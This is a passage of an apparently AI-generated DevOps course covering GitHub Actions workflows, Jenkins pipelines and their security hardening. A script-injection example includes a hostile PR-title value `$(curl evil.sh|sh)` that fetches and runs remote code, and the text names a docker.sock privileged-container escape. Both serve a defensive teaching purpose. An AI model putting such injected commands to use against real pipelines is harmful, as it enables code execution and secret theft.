    PRT -- "UNSAFE checkout of head.sha (blocked by checkout@v7 default!)" --> RCE["Attacker code steals secrets / pushes to main!"]
    PRT -- "SAFE: actions/checkout@v7 default (refuses fork PR code!)" --> OK["Safe metadata-only check OR isolated workflow"]
```

> **2026 Security Guarantee:** `actions/checkout@v7` **refuses by default** to check out untrusted fork PR code inside `pull_request_target` or `workflow_run` unless someone explicitly adds `allow-unsafe-pr-checkout: true`—never bypass it!

### Branch, Path, Tag Filters & Conditionals

```yaml
on:
  push:
    branches: [main, "release/*"]
    tags: ["v*"]
    paths: ["services/orders/**", "pom.xml"]
    paths-ignore: ["**/*.md", "docs/**"]
```
- **Tip:** Never pair `paths:` filters with a **required Ruleset status check**, or PRs touching only `README.md` sit stuck "Expected — Waiting for status to be reported"! Instead, add a tiny summary aggregator job that always runs (`if: always()`).
- Use `if: github.event_name == 'push' && github.ref == 'refs/heads/main'` to skip publish/deploy steps on PRs.

---

<!-- SOURCE: chapters/phase_07_github_actions/03_subsection_c_advanced_engineering.md -->

# Phase 07 (Part 3) — Subsection C: Advanced Workflow Engineering

## 7.3 DAGs, Matrices, Dynamic Matrices, and Outputs

- **Parallel by default; serialize via `needs:`:** Jobs run concurrently across independent runners. Use `outputs:` to pass small strings (`version`, `image_digest`, `changed_services`) downstream:
  ```yaml
  jobs:
    detect:
      runs-on: ubuntu-latest
      outputs:
        matrix: ${{ steps.set.outputs.matrix }}
      steps:
        - id: set
          run: echo 'matrix=["order-service","catalog-service"]' >> "$GITHUB_OUTPUT"

    build:
      needs: detect
      if: ${{ needs.detect.outputs.matrix != '[]' }}
      strategy:
        fail-fast: false        # Show ALL broken services, don't cancel siblings!
        matrix:
          service: ${{ fromJSON(needs.detect.outputs.matrix) }}
      runs-on: ubuntu-latest
      steps:
        - run: echo "Building ${{ matrix.service }}"
  ```
- **Concurrency & Cancellation:**
  ```yaml
  concurrency:
    group: ${{ github.workflow }}-${{ github.ref }}
    cancel-in-progress: true    # TRUE for PR CI; FALSE for production deploys (never kill mid-terraform-apply!)
  ```

## 7.4 Reusable Workflows vs. Composite, JavaScript, and Docker Actions

| Mechanism | Purpose | Supports Secrets / Multiple Jobs? | Runs On |
| :--- | :--- | :--- | :--- |
| **Reusable Workflow (`workflow_call`)** | Standardize full multi-job pipelines across 50 repos | **Yes** (multi-job, Environments, explicit `secrets:`) | Caller's runners |
| **Composite Action (`action.yml`)** | Reuse a sequence of shell/action steps inside one job | Uses caller step env/inputs | Any OS |
| **JavaScript Action (Node 24)** | Fast cross-platform API/logic actions | Yes (via inputs) | Linux/macOS/Windows |
| **Docker Action (`Dockerfile`)** | Bundle arbitrary CLI tools cleanly | Yes (via inputs/env) | **Linux runners only** |

**Rule of Thumb:** Start with a **composite action** for shared setup steps (`setup-java` + Maven cache + auth), graduate to **`workflow_call` reusable workflows** for org-wide build/scan/deploy contracts, and write **JS/Docker actions** only when reusable logic genuinely outgrows shell scripts.

---

<!-- SOURCE: chapters/phase_07_github_actions/04_subsection_d_stack_ci.md -->

# Phase 07 (Part 4) — Subsection D: CI for Java, Python/FastAPI, React/Angular, and AI/ML

## 7.5 Four Stack-Specific CI Blueprints

| Stack | Runtime Setup Action | Key CI Stages | Critical Cache / Artifact |
| :--- | :--- | :--- | :--- |
| **Java & Spring Boot** | `actions/setup-java@v6` (`temurin`, `25`/`21`, `cache: maven`) | `./mvnw -B verify` (JUnit 6 / TestNG, Failsafe ITs, JaCoCo, SonarQube, JAR) | `~/.m2/repository`, JAR + JaCoCo XML |
| **Python & FastAPI** | `actions/setup-python@v7` (`3.13`/`3.14`) + `uv` | `uv sync --frozen`, `ruff check`, `mypy`/`pyright`, `pytest --cov`, wheel build | `uv` cache, coverage XML, `.whl` |
| **React & Angular** | `actions/setup-node@v7` (`22`/`24`, npm cache built-in; or `pnpm`) | `npm ci` / `pnpm install --frozen-lockfile`, lint, typecheck, unit tests, `build` | npm/pnpm store, `dist/` bundle |
| **AI & Machine Learning** | `actions/setup-python@v7` + `uv` | Data schema validation, unit tests, **eval-set threshold gate**, MLflow tracking URI, model artifact hash | Model card + eval metrics JSON (`upload-artifact`) |

> **Remember `setup-node@v7` Breaking Change:** Legacy `NODE_AUTH_TOKEN` implicit fallback was removed—pass registry tokens explicitly if publishing private npm packages!

> **AI CI Cost & Determinism Rule:** Never run full GPU fine-tuning or expensive live LLM calls on every PR commit! Use **mocked/cached VCR fixtures** + **small golden evaluation slices** on PRs, and schedule heavy live eval/MLflow runs nightly (`schedule`) or on release tags (`release`).

---

<!-- SOURCE: chapters/phase_07_github_actions/05_subsection_e_docker.md -->

# Phase 07 (Part 5) — Subsection E: GitHub Actions and Docker

## 7.6 Container Supply-Chain Pipeline (Buildx → Scan → SBOM → Sign → Attest)

```mermaid
flowchart LR
    SRC["Source + Dockerfile (multi-stage)"] --> BX["Buildx + BuildKit (type=gha cache, amd64/arm64)"]
    BX --> TRV["Trivy Image Scan (CRITICAL/HIGH gate)"]
    TRV --> SBOM["Syft / BuildKit SBOM (SPDX / CycloneDX)"]
    SBOM --> PUSH["Push by Immutable Digest (GHCR / ECR / Docker Hub)"]
    PUSH --> SIGN["Cosign Keyless Sign (OIDC) + actions/attest-build-provenance@v4"]
```

- **BuildKit + GHA Cache:** `cache-from: type=gha` and `cache-to: type=gha,mode=max` cuts rebuilds from 5 minutes to ~30 seconds!
- **Tagging Strategy:** **Never deploy `:latest`!** Tag immutably with `sha-<short>` and SemVer `vX.Y.Z` (`docker/metadata-action`) and reference **by `@sha256:...` digest** in Kubernetes/Argo CD (Phases 12–13)!
- **Multi-platform:** `platforms: linux/amd64,linux/arm64` supports AWS Graviton (`arm64` = ~20% cheaper compute!).
- **Registry Auth:**
  - **GHCR (`ghcr.io`):** uses `GITHUB_TOKEN` with `packages: write` (zero extra secrets!).
  - **AWS ECR:** uses **OIDC** + `aws-actions/amazon-ecr-login` (zero static IAM keys!).
  - **Docker Hub:** scoped PAT in secret (avoid account-wide password).
- **Signing & SBOM:** Generate SPDX/CycloneDX SBOM (`provenance: true, sbom: true` in `docker/build-push-action`), sign keyless via **Sigstore Cosign** (Fulcio/Rekor using GitHub OIDC!), and attach SLSA provenance via **`actions/attest-build-provenance@v4`** (wrapping `actions/attest`!).

---

<!-- SOURCE: chapters/phase_07_github_actions/06_subsection_f_g_aws_k8s.md -->

# Phase 07 (Part 6) — Subsections F & G: GitHub Actions with AWS and Kubernetes

## 7.7 Subsection F — AWS OIDC Federation (Zero Long-Lived Keys!)

**Never store `AWS_ACCESS_KEY_ID` + `AWS_SECRET_ACCESS_KEY` in GitHub Secrets!** Static keys leak, never expire, and have broad blast radius. Instead, configure **OpenID Connect (OIDC)** between GitHub and AWS IAM:

```mermaid
sequenceDiagram
    participant GHA as "GitHub Actions Runner"
    participant OIDC as "GitHub OIDC Provider"
    participant STS as "AWS STS (AssumeRoleWithWebIdentity)"
    participant AWS as "AWS (ECR / S3 / ECS / EKS / Terraform)"

    GHA->>OIDC: Request signed JWT (permissions: id-token: write)
    OIDC-->>GHA: Short-lived JWT (sub=repo:org/repo:environment:prod)
    GHA->>STS: Exchange JWT for temporary STS creds (15-60m TTL)
    STS->>STS: Verify IAM Trust Policy matches exact repo + branch/env!
    STS-->>GHA: Temp AccessKeyId + SecretAccessKey + SessionToken
    GHA->>AWS: Deploy ECR / S3 / ECS / EKS / Terraform
```

**Critical IAM Trust Policy Condition:** Always restrict `token.actions.githubusercontent.com:sub` to the exact repo **and** branch/environment (e.g., `repo:rohitlavate97/devops-guide:environment:prod`), **never** `repo:org/*`!

**AWS Target Integration Patterns:**
- **S3 / CloudFront (React/Angular):** `aws s3 sync dist/ s3://... --delete` + CloudFront invalidation.
- **EC2:** SSM Send-Command (`aws ssm send-command`) — zero inbound SSH port 22!
- **ECR + ECS:** Build/push image → render task definition with immutable digest → `aws ecs update-service --force-new-deployment` + `wait services-stable`.
- **EKS:** `aws eks update-kubeconfig --name <cluster>` → `helm upgrade --install --atomic` (details in Phase 12).
- **Terraform:** `plan` on PR (comment diff, read-only role!), `apply` on `main` (write role scoped via GitHub Environment approval!).

## 7.8 Subsection G — GitHub Actions & Kubernetes / GitOps

- **Auth:** Short-lived OIDC tokens (`aws eks update-kubeconfig` or kubeconfig **never** committed!).
- **Validate BEFORE deploy:** `helm lint`, `helm template | kubeconform -strict`, `kubectl apply --dry-run=server`.
- **Rollout safety:** `helm upgrade --install --atomic --timeout 5m` or `kubectl rollout status deployment/order-service --timeout=180s` (auto-rollback on failed readiness probes!).
- **Modern Best Practice (Push vs. Pull GitOps — Phase 13):** Instead of giving CI direct cluster-admin write access to prod EKS, have GitHub Actions **commit the new image digest into a GitOps manifest repo** and let **Argo CD** reconcile inside the cluster!

---

<!-- SOURCE: chapters/phase_07_github_actions/07_subsection_h_security.md -->

# Phase 07 (Part 7) — Subsection H: GitHub Actions Security Hardening

## 7.9 Enterprise Security Checklist (Every Control Explained)

1. **Least-Privilege `GITHUB_TOKEN`:** Set workflow-level `permissions: {}` or `permissions: contents: read`, and elevate *only* on the specific job needing `packages: write`, `id-token: write`, or `security-events: write`.
2. **Three Secret Tiers:** **Repository** (lowest scope) < **Organization** (shared allow-listed repos) < **Environment** (`prod` secrets released *only* after manual reviewer approval + branch restriction!). Prefer **OIDC** over static cloud keys!
3. **Secret Masking Pitfall:** GitHub masks exact secret strings—**it does NOT mask base64/JSON-escaped transforms** (`echo "$SECRET" | base64` prints plaintext!). Never echo secrets.
4. **Script Injection Prevention (CRITICAL!):** **NEVER** interpolate untrusted `${{ github.event.pull_request.title }}`, branch names, or commit messages directly inside `run:`:
   ```yaml
   # VULNERABLE — attacker PR title `$(curl evil.sh|sh)` executes!
   # run: echo "${{ github.event.pull_request.title }}"

   # SAFE — pass through environment variable!
   env:
     PR_TITLE: ${{ github.event.pull_request.title }}
   run: printf '%s\n' "$PR_TITLE"
   ```
5. **SHA-Pin Third-Party Actions:** Mutable tags (`@v4`, `@main`) can be hijacked (as seen in real-world supply-chain compromises!). Pin external actions to their **40-char commit SHA** with a version comment (`uses: third-party/action@<40-hex-sha> # v4.1.0`) and let **Dependabot** update SHAs weekly!
6. **CodeQL (`github/codeql-action@v4`, Node 24):** Automated semantic SAST scanning on PRs & weekly schedule.
7. **Dependabot & Dependency Review (`actions/dependency-review-action`):** Fail PRs introducing new `HIGH`/`CRITICAL` CVEs or banned copyleft licenses before merge!
8. **Artifact Attestations (`actions/attest-build-provenance@v4` / `actions/attest`):** Cryptographically prove a binary/container came from *this* repo, commit, and workflow—verifiable at runtime/admission (Phase 15!).
9. **Hardened Self-Hosted Runners:** Ephemeral VMs/Kubernetes ARC pods, private repos only, restricted egress firewall, non-root execution, runner version `>= 2.327.1`, separate runner pools for untrusted PRs vs. prod deploys!

---

<!-- SOURCE: chapters/phase_07_github_actions/08_subsection_i_gha_vs_jenkins.md -->

# Phase 07 (Part 8) — Subsection I: GitHub Actions vs. Jenkins

## 7.10 Eleven-Dimension Enterprise Comparison

| Dimension | **GitHub Actions** | **Jenkins (Phase 08)** |
| :--- | :--- | :--- |
| **Architecture** | Managed SaaS event-driven control plane + ephemeral runners | Self-hosted Java controller + distributed agents |
| **Runner / Agent Mgmt** | Zero ops (hosted); K8s ARC for self-hosted | You patch/upgrade controller, Java, plugins, agents, HA |
| **Scalability** | Elastic burst horizontally in seconds | Scales well with K8s/EC2 agent plugins; controller can bottleneck |
| **Security Model** | Native OIDC, Environments, Rulesets, Push Protection, `GITHUB_TOKEN` | Requires careful RBAC, Vault/Creds plugin, agent isolation, plugin CVE patching |
| **Reusability** | Marketplace Actions + `workflow_call` + Composite Actions | 1,800+ plugins + Groovy Shared Libraries (powerful, fragile upgrades!) |
| **Maintenance Burden** | **Very low** | **High** (plugin dependency hell!) |
| **Cost Model** | Free tier + per-minute billing (private repos; watch heavy monorepos!) | Compute-only infra cost + **engineer ops labor** (often dominates!) |
| **Enterprise Adoption** | Default for new cloud-native/GitHub teams | Deeply entrenched in banks, legacy on-prem, air-gapped fleets |
| **Cloud Integration** | First-class OIDC to AWS/Azure/GCP | Good via plugins / IAM instance roles |
| **Kubernetes Integration** | Excellent (`helm`, Argo CD, ARC runners) | Strong (Jenkins Kubernetes plugin ephemeral pod agents) |
| **Best Use Cases** | GitHub-hosted code, OSS, SaaS, fast OIDC/Docker/K8s CI/CD | Complex custom Groovy pipelines, non-GitHub VCS, air-gapped on-prem, legacy enterprise migrations |

## When to Choose Which — Or Both Together!

- **Choose GitHub Actions** when your source lives on GitHub and you want minimal platform maintenance, native PR/Ruleset/CodeQL/OIDC integration, and modern reusable YAML.
- **Choose Jenkins** when compliance mandates fully air-gapped self-hosted orchestration, non-GitHub VCS (Bitbucket Server/Perforce), or massive existing Groovy Shared Library investments.
- **Hybrid ("Both Together"):** Common in enterprises migrating gradually—keep **GitHub Actions** for fast PR CI, linting, CodeQL, Docker builds, and security gates, while triggering legacy **Jenkins** jobs via webhook/API strictly for mainframe/on-prem release steps until retired!

---

<!-- SOURCE: chapters/phase_07_github_actions/09_projects_01_to_08_guide.md -->

# Phase 07 (Part 9) — All 8 Practical Projects Guide (`projects/phase-07-github-actions/`)

## 7.11 Portfolio Matrix (All 8 Required Projects)

| # | Workflow File | Stack / Capability | Security & Reliability Highlights |
| :---: | :--- | :--- | :--- |
| **1** | `workflows/01-java-spring-ci.yml` | Maven 3.9, JDK 21, `setup-java@v6`, JaCoCo artifact, **CodeQL `v4`** | Separate `security-events: write` only on `codeql` job; `cancel-in-progress: true` |
| **2** | `workflows/02-fullstack-ci.yml` | Parallel **Java 25** + **Python 3.13** + **Node 24** (`setup-node@v7`) | `gate-summary` (`if: always()`) avoids stuck path-filtered Ruleset checks! |
| **3** | `workflows/03-docker-publish-sign.yml` | Buildx + BuildKit GHA cache + multi-arch `amd64`/`arm64` + GHCR + SBOM | Immutable `sha-`/SemVer tags, **`actions/attest-build-provenance@v4`**, `cancel-in-progress: false` |
| **4** | `workflows/04-aws-oidc-deploy.yml` | AWS **OIDC** (`configure-aws-credentials@v4`) → ECS rolling wait | Zero static IAM keys! Scoped via GitHub Environment (`staging`/`prod`) |
| **5** | `workflows/05-k8s-helm-deploy.yml` | EKS kubeconfig via OIDC → `helm lint` → `helm upgrade --atomic` | Auto-rollback on failed probes; immutable `sha256` digest input |
| **6** | `workflows/06-terraform-cicd.yml` | `fmt`/`init`/`validate` PR check → `apply` on `main` | `production` Environment approval gate; `cancel-in-progress: false` |
| **7** | `workflows/07-ai-ml-ci.yml` | `setup-python@v7` + `cache@v6` (`uv`) + data/eval threshold + MLflow hook | Nightly `schedule` + path-filtered PR eval slice (controls GPU/API cost!) |
| **8** | `workflows/08-enterprise-multi-env.yml` | `release: published` → `dev` → `staging` → `production` | Uses reusable Composite Action; **zero rebuild** between environments! |

### Enterprise Promotion Flow (Project 08)

```mermaid
flowchart LR
    REL["Signed Release Tag vX.Y.Z"] --> DEV["deploy-dev (composite action)"]
    DEV --> STG["deploy-staging (smoke & contract tests)"]
    STG --> GATE["Environment Approval Gate (production + branch rule)"]
    GATE --> PROD["deploy-prod (exact same immutable digest!)"]
```

### Verification & Testing Notes
- Static linter (`scripts/validate_workflows.py`) checks least-privilege `permissions:`, `concurrency:`, zero `::set-output`, zero static `AWS_SECRET_ACCESS_KEY`, `actions/checkout@v7`+, `pull_request_target` fork safety, and **blocks `${{ github.event.* }}` script injection inside `run:`**!
- Live execution of Docker/AWS/EKS/Terraform/CodeQL workflows requires a GitHub repository, OIDC IAM roles, and target clusters (built in **Phases 09–13**). Always replace `@vX` tags with 40-char commit SHAs in regulated production repos!

---

<!-- SOURCE: chapters/phase_07_github_actions/10_exercises_and_interviews.md -->

# Phase 07 (Part 10) — Practical Exercises and Interview Preparation

## 7.12 Hands-On Exercises (Section H)
- **Beginner:** (1) Write a 2-job workflow passing a version string via `$GITHUB_OUTPUT` + `needs.<job>.outputs`; (2) compare `actions/cache@v6` vs `actions/upload-artifact@v4`; (3) add a Markdown table to `$GITHUB_STEP_SUMMARY`; (4) fix a deprecated `::set-output` snippet.
- **Intermediate:** (5) Convert Project 01 into a **reusable workflow (`workflow_call`)** called by two repos; (6) build a **dynamic matrix** detecting only changed services in `services/*`; (7) configure `concurrency:` safely (`cancel-in-progress: true` for PR vs `false` for Terraform apply); (8) add a negative test in `validate_workflows.py` catching `pull_request_target` + `allow-unsafe-pr-checkout: true`.
- **Advanced:** (9) Wire real **GitHub OIDC → AWS IAM Role** restricting `sub` to `repo:org/repo:environment:prod` and confirm `aws sts get-caller-identity` with zero static keys; (10) publish a multi-arch `amd64/arm64` image to GHCR with **SBOM + `actions/attest-build-provenance@v4`** and verify via `gh attestation verify`; (11) run **actionlint** + Dependabot SHA pinning; (12) architect an ephemeral **ARC (Actions Runner Controller)** self-hosted runner pool inside Kubernetes with isolated egress!

## 7.13 Interview Preparation (Section I)
1. **Why is `pull_request_target` dangerous?** Runs base-branch workflow with **write `GITHUB_TOKEN` + repo secrets** even for external fork PRs. Checking out untrusted fork code enables immediate RCE & secret theft (**"pwn request"**). `actions/checkout@v7` blocks that by default!
2. **How do you stop script injection in `run:` steps?** Never interpolate `${{ github.event.pull_request.title }}` directly inside `run:`—bind it to an `env:` variable and quote `"$PR_TITLE"` in shell.
3. **Why use AWS OIDC instead of `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`?** Short-lived JWT exchanged via STS (`AssumeRoleWithWebIdentity`, 15–60m TTL), zero static secrets to leak/rotate, fine-grained IAM trust scoped to exact `repo` + `environment`.
4. **Why pin third-party actions to a 40-char commit SHA?** Branch/major tags (`@v4`) are mutable and can be force-pushed after maintainer account compromise; SHAs are immutable content hashes (updated cleanly via Dependabot).
5. **Artifacts vs. Cache?** Cache (`actions/cache@v6`) accelerates *re-downloadable deps* (miss must be non-fatal); Artifacts (`upload-artifact@v4+`) transfer *built outputs/reports* across jobs or retention windows.
6. **Why set `cancel-in-progress: false` for Terraform/deploys?** Killing a runner mid-`terraform apply` leaves locked state and half-created cloud resources; queue deploys sequentially instead!
7. **GitHub Actions vs. Jenkins?** GHA wins for GitHub-hosted cloud-native orgs (zero control-plane maintenance, native OIDC/Rulesets/CodeQL); Jenkins fits air-gapped on-prem, non-GitHub VCS, or heavy legacy Groovy investments. Hybrid setups use GHA for PR CI and Jenkins strictly for legacy releases.
8. **Why do path filters break required Ruleset checks?** Skipping the workflow leaves the required check permanently pending on doc-only PRs. Use a lightweight always-running summary job (`if: always()`)!
9. **Self-hosted runner #1 rule?** Ephemeral single-job VMs/ARC pods only, private repos only, runner `>= 2.327.1` for Node 24 actions, zero shared caches between untrusted PRs and prod deploys.
10. **What does `actions/attest-build-provenance@v4` produce?** Cryptographically signed SLSA build provenance attestations binding an image/artifact digest to the exact repo, commit SHA, and workflow—verifiable before production admission (Phase 15!).

---

<!-- SOURCE: chapters/phase_07_github_actions/11_phase07_summary_and_references.md -->

# Phase 07 Summary, Checkpoints, and Handoff to Phase 08

- **All 9 subsections (A–I) & all 8 practical workflows completed** (`actions/checkout@v7`, `setup-java@v6`, `setup-python@v7`, `setup-node@v7`, `cache@v6`, `codeql-action@v4`, `attest-build-provenance@v4`, AWS OIDC, Helm atomic, Terraform, AI/ML CI, enterprise multi-env, GHA vs Jenkins 11-dimension comparison).
- **Project Suite:** `projects/phase-07-github-actions/` (8 workflows + composite action + security linter + negative injection tests).
- **Handoff to Phase 08:** **Phase 08 — Jenkins and Enterprise CI/CD Engineering** covers self-hosted controller/agent architecture, Declarative & Scripted `Jenkinsfile`, Shared Libraries, credentials, distributed Docker/Kubernetes agents, and enterprise microservice pipelines!

Reply **`CONTINUE TO PHASE 08`** when ready.

---

<!-- SOURCE: chapters/phase_08_jenkins/01_part1_architecture_pipelines.md -->

# Phase 08 — Jenkins and Enterprise CI/CD Engineering

> **Verified Phase 08 Baseline (December 2026):**  
> **Jenkins LTS:** **`2.580.3`** (Nov 25, 2026) — **requires OpenJDK 21 or OpenJDK 25** (Java 17 EOL on LTS post-`2.541.x` under Jenkins' 2+2+2 policy!)  
> **Companion Project:** `projects/phase-08-jenkins-enterprise/` — *Enterprise Jenkins Pipeline for Spring Boot Microservices*

---

## 8.1 Jenkins Architecture: Controller & Distributed Agents (Topics 1–4, 15)

Jenkins runs as a **Java controller** (formerly "master") coordinating **distributed ephemeral agents** over inbound WebSocket/JNLP or SSH. **Enterprise Rule #1: Set `numExecutors: 0` on the controller!** Running untrusted builds on the controller exposes `JENKINS_HOME`, encryption keys, and every credential to build scripts.

```mermaid
flowchart TB
    GH["GitHub Webhook (HMAC-verified)"] --> CTL["Jenkins 2.580.3 Controller (numExecutors: 0, JCasC, JDK 21/25)"]
    CTL -- "Kubernetes Plugin (ephemeral pod per build!)" --> A1["Pod Agent: maven (JDK 21/25 + cache)"]
    CTL -- "WebSocket / SSH Agent" --> A2["Pod Agent: trivy / docker-buildkit"]
    CTL -- "Read-only Vault / Credentials Plugin" --> VLT["Secrets Manager / Vault"]
    A1 & A2 --> REG["Artifact Repo / ECR / GHCR"]
```

- **Installation:** Deploy Jenkins LTS via pinned container image (`jenkins/jenkins:2.580.3-lts-jdk21`) managed declaratively by **JCasC (Jenkins Configuration as Code)** — *never* click-ops configure controllers manually!
- **Freestyle Jobs vs. Pipelines:** Freestyle jobs live in XML on the controller (no code review, no rollback, fragile). **Always use Pipelines-as-Code (`Jenkinsfile` in Git)!**

## 8.2 Declarative vs. Scripted Pipelines & Core Concepts (Topics 5–10, 13–14)

| Feature | **Declarative Pipeline** (`pipeline { ... }`) | **Scripted Pipeline** (`node { ... }`) |
| :--- | :--- | :--- |
| **Syntax & Guardrails** | Strict validated schema; `post {}`, `when {}`, `options {}`, `agent {}` | Arbitrary Groovy (`try/catch/finally`, loops) |
| **Recommended Use** | **90%+ of enterprise pipelines** (readable, uniform, lintable!) | Dynamic library internals inside `vars/*.groovy` |

- **Essential `options {}`:** `disableConcurrentBuilds()`, `timeout(time: 30, unit: 'MINUTES')`, `buildDiscarder(logRotator(numToKeepStr: '30'))`, `timestamps()`.
- **Parallel Execution:** Run independent stages (`Unit Tests`, `Static Analysis`, `SCA Scan`) concurrently inside `parallel { ... }` (`failFast true` when fast feedback matters).
- **Webhooks:** Configure GitHub Webhook with **HMAC secret verification** pointing to `/github-webhook/`—never poll Git on cron (`pollSCM`)!
- **Artifacts & Notifications:** Archive reports/JAR metadata via `archiveArtifacts` (push release binaries to Nexus/Artifactory/ECR, *not* controller disk!), publish JUnit XML via `junit`, notify Slack/email inside `post { failure { ... } }`.

---

<!-- SOURCE: chapters/phase_08_jenkins/02_part2_shared_libs_security_k8s.md -->

# Phase 08 (Part 2) — Shared Libraries, Credentials, Security, Docker, Kubernetes & Hybrid CI/CD

## 8.3 Credentials & Shared Libraries (Topics 11–12)

- **Credentials:** Use **`withCredentials([string(credentialsId: '...', variable: 'TOKEN')])`** — **never** interpolate Groovy double-quoted strings containing secrets (`sh "curl -H 'Bearer ${TOKEN}'"` logs plaintext AND triggers CPS warning!). Always use **single quotes** (`sh 'curl -H "Bearer $TOKEN"'`) so the shell expands the masked env var!
- **Shared Libraries:** Centralize pipeline logic across 50 microservices in a separate Git repo (`vars/nexusSpringPipeline.groovy`, `src/com/nexusflow/*`), **pinned to a release tag** (`@Library('nexus-shared-lib@v2.1.0') _`), never `@main`!

## 8.4 Pipeline Security & Enterprise Design (Topics 16, 20)

1. **`numExecutors: 0`** on controller + **ephemeral agents** destroyed after every build.
2. **RBAC + Folder Scoping:** `role-strategy` or matrix auth so Team A's jobs cannot read Team B's credentials.
3. **Groovy Sandbox:** Never disable script approval for developers; restrict `@Library` modifications via `CODEOWNERS` (Phase 03!).
4. **Plugin Governance:** Freeze tested plugin versions via `plugins.txt` baked into the Jenkins container image; patch CVEs monthly!
5. **Backup & DR:** Back up `JENKINS_HOME` (excluding ephemeral `workspace/`!) using Phase 04's **3-2-1-1-0** rule; keep config reproducible via JCasC so controller rebuild takes `< 10 minutes`.

## 8.5 Jenkins + Docker, Kubernetes & Hybrid GitHub Actions (Topics 17–19)

- **Jenkins with Docker:** Use rootless BuildKit or Kaniko/Buildx sidecars inside agents — **avoid mounting `/var/run/docker.sock` directly from untrusted jobs** (grants effective host root!).
- **Jenkins with Kubernetes:** The `kubernetes` plugin spins up **multi-container ephemeral pods** (`jnlp`, `maven`, `trivy`) on demand and tears them down immediately upon build completion—zero idle agent compute cost!
- **Hybrid with GitHub Actions (Topic 17):** Keep **GitHub Actions** for fast PR CI, CodeQL, Dependabot, and PR ruleset checks; trigger **Jenkins** via authenticated `POST /job/.../buildWithParameters` (or `repository_dispatch`) *only* for air-gapped on-prem deployments or legacy Groovy release orchestration during migration.

---

<!-- SOURCE: chapters/phase_08_jenkins/03_project_08_jenkins_enterprise.md -->

# Phase 08 (Part 3) — Industry Project 08: Enterprise Jenkins Pipeline for Spring Boot Microservices

> **Project Directory:** `projects/phase-08-jenkins-enterprise/`  
> **Verified Baseline:** **Jenkins LTS `2.580.3`** (OpenJDK 21/25), **Maven `3.9.16`**, JCasC, Kubernetes ephemeral pod agents

- **Business Scenario & Problem:** Enterprises with regulated networks or legacy Groovy investments need standardized Spring Boot CI/CD without click-ops Freestyle jobs, insecure controller builds, or secret leakage in double-quoted Groovy `sh` steps.
- **Architecture:** Thin microservice `Jenkinsfile` → pinned `@Library('nexus-shared-lib@v1.0.0')` → **JCasC** controller (`numExecutors: 0`, RBAC) → ephemeral non-root **Kubernetes pod agent** (`maven:3.9.16-eclipse-temurin-21` + `trivy`) → parallel SonarQube & Trivy gates → `main`-only publish → `cleanWs()`.
- **Deliverables:** `Jenkinsfile`, `vars/nexusSpringPipeline.groovy`, `casc/jenkins.yaml`, `k8s/agent-pod.yaml`, `docker-compose.yml` (`127.0.0.1:8088`), `scripts/validate_jenkins_repo.py`, `tests/test_jenkins_project.py`.
- **Lab Verification:** Run `docker compose up -d` on a Docker host for live JCasC UI (`127.0.0.1:8088`); offline validation runs `validate_jenkins_repo.py` and `test_jenkins_project.py`.

---

<!-- SOURCE: chapters/phase_08_jenkins/04_exercises_and_interviews.md -->

# Phase 08 (Part 4) — Practical Exercises and Interview Preparation

## 8.6 Practical Exercises (Section H)
- **Beginner:** (1) Boot `docker compose up -d` and verify `numExecutors: 0` in UI; (2) write a 3-stage Declarative `Jenkinsfile` with `post { always {} }`; (3) explain `agent none` vs stage-level agents; (4) configure `logRotator` retention.
- **Intermediate:** (5) Add a `when { changeRequest() }` branch check and `parallel` test stages; (6) replace a Groovy double-quoted secret `sh "..."` with safe single-quoted `sh '...'`; (7) configure GitHub HMAC webhook delivery; (8) add `plugins.txt` pinning inside a custom Jenkins Dockerfile.
- **Advanced:** (9) Deploy Jenkins on Kubernetes with Helm + ephemeral pod agents (Phase 12); (10) back up & restore `JENKINS_HOME` (excluding `workspace/`) and rebuild from JCasC in `< 10 min`; (11) wire GitHub Actions PR CI calling a Jenkins release endpoint; (12) enforce shared-library approvals with `CODEOWNERS` + Jenkins Groovy Sandbox.

## 8.7 Interview Preparation (Section I)
1. **Why MUST `numExecutors` be `0` on the controller?** Building on the controller lets arbitrary build scripts read `JENKINS_HOME`, `secrets/master.key`, and every credential across all teams!
2. **Why single-quote `sh 'curl -H "Bearer $TOKEN"'` instead of double-quoting?** Groovy interpolates `${TOKEN}` *before* passing the script to shell, printing plaintext secrets and breaking CPS masking; single quotes let the shell read the masked environment variable safely.
3. **Declarative vs. Scripted pipelines?** Declarative provides a validated, uniform schema ideal for 90%+ of service repos; Scripted Groovy powers flexible helpers inside Shared Libraries (`vars/*.groovy`).
4. **Why pin `@Library('lib@v1.0.0')` instead of `@main`?** Unpinned libraries allow a single commit to silently alter or break hundreds of enterprise pipelines simultaneously.
5. **What is JCasC?** *Jenkins Configuration as Code* declaratively defines security, RBAC, libraries, clouds, and env vars in Git-reviewed YAML so controllers are disposable and reproducible.
6. **Why avoid mounting `/var/run/docker.sock` inside Jenkins agents?** Any build can spawn a `--privileged -v /:/host` container and gain full root on the underlying node.
7. **Jenkins LTS Java requirement in late 2026?** Jenkins `2.580.3` requires **OpenJDK 21 or OpenJDK 25** (Java 17 support ended after `2.541.x`!).
8. **How do Jenkins & GitHub Actions coexist?** GHA handles PR CI, CodeQL, Dependabot, and cloud OIDC; Jenkins handles air-gapped on-prem or legacy Groovy release orchestration until migrated.

---

<!-- SOURCE: chapters/phase_08_jenkins/05_phase08_summary_and_references.md -->

# Phase 08 Summary, Checkpoints, and Handoff to Phase 09

- **All 20 of 20 topics completed** (`Jenkins LTS 2.580.3`, OpenJDK 21/25, controller/agents, Declarative & Scripted, Shared Libraries, JCasC, RBAC, single-quoted secret hygiene, Docker/Kubernetes pod agents, hybrid GitHub Actions integration).
- **Project 08:** `projects/phase-08-jenkins-enterprise/`.
- **Handoff to Phase 09:** Both GitHub Actions (07) and Jenkins (08) now build and ship artifacts—**Phase 09 (Docker and Container Engineering)** packages **Spring Boot, PostgreSQL, Redis, Kafka, and Nginx** into hardened, optimized, multi-stage OCI containers with Docker Compose!

Reply **`CONTINUE TO PHASE 09`** when ready.

---

<!-- SOURCE: chapters/phase_09_docker/01_part1_architecture_dockerfile_compose.md -->

# Phase 09 — Docker and Container Engineering

> **Verified Phase 09 Baseline (December 2026):**  
> **Docker Engine:** **v29+** (containerd image store default, BuildKit, Compose Spec — **no `version:` field!**)  
> **Stack Images:** **Eclipse Temurin 21/25**, **PostgreSQL 18** (`VOLUME /var/lib/postgresql`!), **Redis 8.2** (or **Valkey**), **Apache Kafka 4.2.0** (KRaft, ZooKeeper-free!), **NGINX 1.30**  
> **Companion Project:** `projects/phase-09-docker-stack/`

---

## 9.1 Containers vs. VMs & Docker Architecture (Topics 1–5)

